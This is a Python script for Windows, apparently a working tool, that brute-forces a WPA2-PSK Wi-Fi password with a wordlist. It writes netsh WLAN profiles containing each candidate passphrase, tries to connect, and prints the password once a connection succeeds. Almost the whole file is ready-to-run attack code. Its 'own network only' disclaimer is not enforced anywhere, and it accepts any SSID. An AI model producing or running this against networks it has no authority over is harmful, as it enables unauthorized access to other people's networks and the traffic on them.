#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
WiFi Password Tester Tool - Interactive Mode
Educational / Security Testing Tool ONLY
Use only on networks you OWN or have explicit permission to test.
"""

import subprocess
import time
import os
import sys
import math
from pathlib import Path

def banner():
    print("""
\x1b[1;33m
██╗    ██╗██╗███████╗██╗
██║    ██║██║██╔════╝██║
██║ █╗ ██║██║█████╗  ██║
██║███╗██║██║██╔══╝  ██║
╚███╔███╔╝██║██║     ██║
 ╚══╝╚══╝ ╚═╝╚═╝     ╚═╝

████████╗███████╗███████╗████████╗███████╗██████╗
╚══██╔══╝██╔════╝██╔════╝╚══██╔══╝██╔════╝██╔══██╗
   ██║   █████╗  ███████╗   ██║   █████╗  ██████╔╝
   ██║   ██╔══╝  ╚════██║   ██║   ██╔══╝  ██╔══██╗
   ██║   ███████╗███████║   ██║   ███████╗██║  ██║
   ╚═╝   ╚══════╝╚══════╝   ╚═╝   ╚══════╝╚═╝  ╚═╝╝
\x1b[0m
    WPA2-PSK Dictionary Attack Tester (Windows netsh method)
    ======================================================
    """)

def is_connected_to_ssid(target_ssid: str) -> bool:
    try:
        output = subprocess.check_output(
            ["netsh", "wlan", "show", "interfaces"],
            text=True, stderr=subprocess.STDOUT
        )
        state = current_ssid = None
        for line in output.splitlines():
            line = line.strip()
            if line.startswith("State"):
                state = line.split(":", 1)[1].strip()
            if line.startswith("SSID") and not line.startswith("BSSID"):
                current_ssid = line.split(":", 1)[1].strip()
        return state == "connected" and current_ssid == target_ssid
    except:
        return False

def get_user_input():
    print("Please enter the following details:")
    print("-" * 50)
    
    ssid = input("SSID (WiFi name): ").strip()
    if not ssid:
        print("SSID cannot be empty!")
        sys.exit(1)
    
    wordlist = input("Wordlist file path (e.g. rockyou.txt or C:/path/to/list.txt): ").strip()
    wordlist_path = Path(wordlist)
    if not wordlist_path.is_file():
        print(f"Error: File not found → {wordlist}")
        sys.exit(1)
    
    while True:
        try:
            delay_str = input("Delay per attempt (seconds, recommended 6-8): ").strip()
            delay = float(delay_str)
            if not math.isfinite(delay):
                raise ValueError
            if delay < 2.0:
                print("Delay too low, setting minimum 4.0 seconds for reliability.")
                delay = 4.0
            break
        except ValueError:
            print("Please enter a valid number (e.g. 7 or 6.5)")
    
    print("-" * 50)
    return ssid, wordlist_path, delay

def main():
    banner()
    
    print("WiFi Password Tester - Interactive Mode")
    print("Use only for educational purposes on YOUR OWN network!\n")
    
    ssid, wordlist_path, delay = get_user_input()
    
    print(f"\nTarget SSID     : {ssid}")
    print(f"Wordlist        : {wordlist_path}")
    print(f"Delay           : {delay:.1f} seconds")
    
    try:
        with open(wordlist_path, "r", encoding="utf-8", errors="ignore") as f:
            passwords = [line.strip() for line in f if line.strip()]
    except Exception as e:
        print(f"Failed to read wordlist: {e}")
        sys.exit(1)
    
    print("\nStarting... (Press Ctrl+C to stop anytime)\n")
    
    temp_xml = "temp_profile.xml"
    
    for idx, password in enumerate(passwords, 1):
        try:
            print(f"[{idx:,}/{len(passwords):,}] Trying: {password:<30}", end="\r", flush=True)
            
            xml_content = f"""<?xml version="1.0"?>
<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
    <name>{ssid}</name>
    <SSIDConfig>
        <SSID><name>{ssid}</name></SSID>
    </SSIDConfig>
    <connectionType>ESS</connectionType>
    <connectionMode>auto</connectionMode>
    <MSM>
        <security>
            <authEncryption>
                <authentication>WPA2PSK</authentication>
                <encryption>AES</encryption>
                <useOneX>false</useOneX>
            </authEncryption>
            <sharedKey>
                <keyType>passPhrase</keyType>
                <protected>false</protected>
                <keyMaterial>{password}</keyMaterial>
            </sharedKey>
        </security>
    </MSM>
</WLANProfile>"""
            
            with open(temp_xml, "w", encoding="utf-8") as f:
                f.write(xml_content)
            
            subprocess.run(["netsh", "wlan", "delete", "profile", f"name={ssid}"], capture_output=True)
            
            add = subprocess.run(
                ["netsh", "wlan", "add", "profile", f"filename={temp_xml}"],
                capture_output=True, text=True
            )
            
            if "is added" not in add.stdout.lower():
                continue
            
            subprocess.run(["netsh", "wlan", "connect", f"name={ssid}"], capture_output=True)
            
            time.sleep(delay)
            
            if is_connected_to_ssid(ssid):
                print("\n" + "═" * 70)
                print(f"  SUCCESS! Password found: {password}")
                print("  Connected! Remember to change it immediately.")
                print("═" * 70)
                break
            
            subprocess.run(["netsh", "wlan", "disconnect"], capture_output=True)
            time.sleep(0.5)
            subprocess.run(["netsh", "wlan", "delete", "profile", f"name={ssid}"], capture_output=True)
            
            if os.path.exists(temp_xml):
                os.remove(temp_xml)
                
        except KeyboardInterrupt:
            print("\nStopped by user.")
            break
        except Exception as e:
            print(f"\nError: {e}")
            continue
    
    else:
        print("\n" + "═" * 70)
        print("No match found in the wordlist.")
        print("═" * 70)
    
    if os.path.exists(temp_xml):
        os.remove(temp_xml)

if __name__ == "__main__":
    if os.name != 'nt':
        print("This script is for Windows only (uses netsh)")
        sys.exit(1)
    main()
